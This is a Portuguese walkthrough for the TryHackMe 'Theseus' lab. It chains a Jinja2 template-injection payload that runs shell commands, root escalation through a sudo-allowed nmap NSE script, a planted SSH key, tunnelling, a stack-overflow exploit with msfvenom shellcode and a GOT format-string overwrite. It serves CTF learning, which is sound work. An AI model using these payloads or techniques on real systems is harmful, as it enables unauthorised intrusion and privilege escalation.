# Guia para solução da Theseus

[Abrir a sala no TryHackMe](https://tryhackme.com/room/theseus)

A sala começa em uma aplicação web e continua pelos contêineres Minos, Labyrinth e Athens. Inicie a Lab Machine e use uma máquina Linux conectada à VPN. Os IPs da máquina externa e da rede interna podem mudar entre instâncias. Os scripts deste guia usam `requests`, `sshpass` e `msfvenom`.

Depois de clonar este repositório, execute os comandos a partir do diretório do guia:

```bash
cd series/suitguy
```

## Tarefa 1, pergunta 1 - What is the Minos flag?

Identifique os serviços expostos e leia a página web na porta 8080:

```bash
export IP=<IP_DA_LAB_MACHINE>
nmap -Pn -sT -sV -p22,8080 "$IP"
curl -s "http://$IP:8080/"
```

A mensagem embaralhada no rodapé da página aponta para o parâmetro `key`. Teste se ele é interpretado como uma expressão de template Jinja2:

```bash
curl -sG --data-urlencode 'key={{7*7}}' "http://$IP:8080/"
```

O resultado `49` confirma a injeção. O objeto `request` dá acesso ao módulo `os` do Python para executar comandos na VM. Faça primeiro uma consulta de identidade e depois leia o arquivo da primeira prova:

```bash
curl -sG --data-urlencode 'key={{request.application.__globals__.__builtins__.__import__("os").popen("id").read()}}' "http://$IP:8080/"
curl -sG --data-urlencode 'key={{request.application.__globals__.__builtins__.__import__("os").popen("cat /home/minos/Minos_Flag").read()}}' "http://$IP:8080/"
```

O conteúdo de `/home/minos/Minos_Flag` resolve a primeira pergunta.

Resposta: `THM{499...}`

Leia também `/home/minos/Crete_Shores`. A narrativa traz o usuário e a senha para a próxima máquina. O script [minos_ssti.py](scripts/minos_ssti.py) facilita as próximas consultas sem manter um shell reverso:

```bash
python3 scripts/minos_ssti.py "$IP" 'cat /home/minos/Crete_Shores'
python3 scripts/minos_ssti.py "$IP" 'sudo -l; ip -brief addr; ip route'
```

## 2. Descobrir a rede interna

O usuário `minos` pode executar `/usr/bin/nmap` como root sem senha. Confira com `sudo -l`. Use a SSTI para criar um arquivo NSE que chama um comando de shell e execute o Nmap com sudo:

```bash
python3 scripts/minos_ssti.py "$IP" \
  'printf '\''os.execute("id > /tmp/theseus-root-check")'\'' > /tmp/root.nse; sudo /usr/bin/nmap --script /tmp/root.nse >/tmp/theseus-nmap-output 2>&1; cat /tmp/theseus-root-check'
```

O retorno `uid=0(root)` confirma a elevação. O código Lua executa durante o carregamento do arquivo; o Nmap pode reclamar da ausência de `action` depois disso. Examine as interfaces e varra a sub-rede do contêiner, usando o prefixo que aparecer na sua instância:

```bash
python3 scripts/minos_ssti.py "$IP" 'nmap -sn <REDE_INTERNA>/24'
```

A varredura identifica os hosts `Labyrinth.lxd` e `Athens.lxd`. Para acessar a rede interna a partir da máquina de ataque, crie uma chave SSH temporária e instale sua chave pública na conta root de Minos pela mesma técnica NSE. Confirme o acesso antes de abrir os encaminhamentos:

```bash
ssh-keygen -t ed25519 -N '' -f ./theseus_key
python3 scripts/minos_ssti.py "$IP" --install-root-key ./theseus_key.pub
ssh -i ./theseus_key root@"$IP" id
ssh -N -i ./theseus_key \
  -L 127.0.0.1:2222:<IP_LABYRINTH>:22 \
  -L 127.0.0.1:2223:<IP_ATHENS>:22 root@"$IP"
```

Deixe o último comando rodando em outro terminal até terminar as duas máquinas internas.

Entre como o usuário encontrado em `Crete_Shores`, com a senha daquele arquivo:

```bash
ssh -p 2222 <USUARIO_DE_CRETE_SHORES>@127.0.0.1
```

## Tarefa 1, pergunta 2 - What is the Labyrinth flag?

Em Labyrinth, `sudo -l` autoriza o usuário `entrance` a executar `/home/entrance/labyrinth` como `minotaur`. Copie o ELF para sua máquina de ataque e analise `labyrinth` com `objdump`, `readelf` e uma ferramenta de gadgets:

```bash
export SSHPASS='<SENHA_ENCONTRADA_EM_CRETE_SHORES>'
sshpass -e scp -P 2222 entrance@127.0.0.1:/home/entrance/labyrinth ./labyrinth
objdump -d -M intel ./labyrinth | less
readelf -W -l ./labyrinth | grep GNU_STACK
```

A função `labyrinth()` reserva `0x1a0` bytes na pilha, mas lê `0x320` bytes da entrada. O endereço de retorno fica 424 bytes após o início do buffer.

O executável tem pilha executável e contém um gadget `jmp rsp` no endereço `0x40074b`. O script [labyrinth_exploit.py](scripts/labyrinth_exploit.py) cria `424` bytes de preenchimento, o endereço do gadget em little endian e shellcode x64 gerado por `msfvenom`. Ele envia o payload pelo SSH à execução permitida pelo sudo. Use a senha que a sala mostrou em `Crete_Shores` como entrada para o script:

```bash
python3 scripts/labyrinth_exploit.py 2222 'cat /home/minotaur/Labyrinth_Flag'
```

O script imprime o conteúdo de `/home/minotaur/Labyrinth_Flag`, a segunda resposta.

Resposta: `THM{615...}`

O mesmo acesso a `minotaur` permite ler `/home/minotaur/Minotaur`, inspecionar o arquivo `thread` e consultar `sudo -l`. Este último mostra que `minotaur` pode executar `thread` como `ariadne`.

Para copiar o segundo binário e testar sua entrada com precisão, acrescente a chave pública temporária à conta `minotaur` usando o mesmo acesso. Em seguida, entre por SSH no encaminhamento já aberto:

```bash
export PUBKEY="$(cat ./theseus_key.pub)"
python3 scripts/labyrinth_exploit.py 2222 "mkdir -p /home/minotaur/.ssh; echo $PUBKEY >> /home/minotaur/.ssh/authorized_keys; chmod 600 /home/minotaur/.ssh/authorized_keys"
ssh -i ./theseus_key -p 2222 minotaur@127.0.0.1
```

## Tarefa 1, pergunta 3 - What is the Minotaur flag?

Copie `/home/minotaur/thread` para análise. `objdump -d -M intel thread` mostra que a função `thread()` chama `printf(buffer)`, sem uma string de formato fixa, antes de chamar `exit()`. A função `ariadne()` não chamada pelo fluxo normal lê um arquivo de mesmo nome no diretório atual. A entrada controlada pode sobrescrever a entrada `exit` da GOT (`0x601050`) pelo endereço de `ariadne()` (`0x400727`).

```bash
scp -i ./theseus_key -P 2222 minotaur@127.0.0.1:/home/minotaur/thread ./thread
objdump -d -M intel ./thread | less
```

Confirme a posição dos argumentos com `%p.` repetido: os primeiros oito bytes do buffer aparecem no sexto argumento de `printf`. Alinhe o começo dos quatro endereços no byte 48, que corresponde ao argumento 12. O script [thread_exploit.py](scripts/thread_exploit.py) escreve o endereço final em quatro partes de 16 bits com `%hn`. Ele usa um PTY porque `ariadne()` termina com `_exit()`, sem esvaziar o buffer de saída de um pipe comum:

```bash
python3 scripts/thread_exploit.py ./theseus_key 2222
```

O conteúdo retornado é uma credencial da conta `ariadne`. Use-a para entrar por SSH em Labyrinth. No perfil dessa conta, leia `Minotaur_Flag` e `TheReturn`.

```bash
ssh -p 2222 ariadne@127.0.0.1
cat /home/ariadne/Minotaur_Flag
```

O conteúdo de `Minotaur_Flag` é a terceira resposta.

Resposta: `THM{c30...}`

## Tarefa 1, pergunta 4 - What is the Athens flag?

O arquivo `/home/ariadne/ariadne` não é reconhecido como imagem por `file`, mas contém marcadores JPEG e termina em `FF D9`. Os primeiros 11 bytes do cabeçalho JFIF foram zerados. Faça uma cópia para análise e restaure somente esses bytes:

```bash
scp -P 2222 ariadne@127.0.0.1:/home/ariadne/ariadne ./ariadne
xxd -l 40 ./ariadne
```

```python
from pathlib import Path

data = bytearray(Path('ariadne').read_bytes())
data[:11] = bytes.fromhex('ffd8ffe000104a46494600')
Path('ariadne_recovered.jpg').write_bytes(data)
```

Abra `ariadne_recovered.jpg`. A imagem mostra uma palavra junto à costa e outra junto ao rei Aegeus. Use a primeira como nome de usuário **em minúsculas** e a segunda como senha para a conexão SSH de Athens. Use o segundo encaminhamento já aberto:

```bash
ssh -p 2223 <USUARIO_DA_IMAGEM_EM_MINUSCULAS>@127.0.0.1
```

Em Athens, leia `Athens_flag`. A última prova aparece no final do arquivo:

```bash
cat ~/Athens_flag
```

Resposta: `THM{bb2...}`

Remova as chaves públicas temporárias dos perfis em que você as adicionou, apague os payloads e arquivos `.nse` de `/tmp` e feche os túneis SSH ao terminar.

## Arquivos auxiliares

- [labyrinth_exploit.py](scripts/labyrinth_exploit.py) - Reproduz a exploração do Labyrinth.
- [minos_ssti.py](scripts/minos_ssti.py) - Testa a injeção de template no Minos.
- [thread_exploit.py](scripts/thread_exploit.py) - Automatiza a etapa de exploração dos threads.

[Voltar à série SuitGuy](README.md)
